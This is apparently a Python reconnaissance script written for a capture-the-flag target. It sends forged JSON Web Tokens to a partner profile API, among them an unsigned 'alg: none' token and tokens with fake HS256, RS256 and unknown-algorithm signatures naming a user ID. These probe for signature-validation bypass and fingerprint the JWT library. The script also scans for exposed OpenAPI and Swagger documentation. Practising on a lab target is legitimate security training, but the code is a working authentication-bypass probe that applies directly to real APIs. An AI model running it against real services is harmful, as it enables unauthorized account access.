import json, urllib.request, urllib.error, time, base64
BASE="https://55ff1f81eab49bd68d17.ctfbox.net"
def req(method, path, token=None, data=None, raw=None, headers=None):
    h={"Accept":"application/json","User-Agent":"argus/1.0"}
    if token: h["Authorization"]="Bearer "+token
    if headers: h.update(headers)
    body=None
    if data is not None:
        body=json.dumps(data).encode(); h.setdefault("Content-Type","application/json")
    if raw is not None:
        body=raw; h.setdefault("Content-Type","application/json")
    r=urllib.request.Request(BASE+path, data=body, headers=h, method=method)
    try:
        with urllib.request.urlopen(r, timeout=30) as resp:
            return resp.status, resp.read().decode()
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode()
    except Exception as e:
        return -1, str(e)

# 1. malformed tokens to reveal library
def b64(b): return base64.urlsafe_b64encode(b).rstrip(b"=").decode()
tests={
 "garbage":"notatoken",
 "two_parts":"aaa.bbb",
 "three_parts":"aaa.bbb.ccc",
 "alg_none_hdr": b64(b'{"alg":"none","typ":"JWT"}')+"."+b64(b'{"sub":"PA-COCHVMFM"}')+".",
 "alg_HS256_bad": b64(b'{"alg":"HS256","typ":"JWT"}')+"."+b64(b'{"sub":"PA-COCHVMFM"}')+"."+b64(b'x'*32),
 "alg_RS256_bad": b64(b'{"alg":"RS256","typ":"JWT"}')+"."+b64(b'{"sub":"PA-COCHVMFM"}')+"."+b64(b'x'*256),
 "alg_unknown": b64(b'{"alg":"XX999","typ":"JWT"}')+"."+b64(b'{"sub":"PA-COCHVMFM"}')+"."+b64(b'x'*32),
}
print("== malformed JWT ==")
for k,t in tests.items():
    s,b=req("GET","/api/partner/v2/profile",token=t)
    print(k, s, b[:200])

print("== spec/docs ==")
for p in ["/openapi.json","/api/openapi.json","/swagger.json","/api/docs","/docs","/api/v1/openapi.json","/api/partner/openapi.json"]:
    s,b=req("GET",p)
    if s!=404: print(p, s, b[:200])
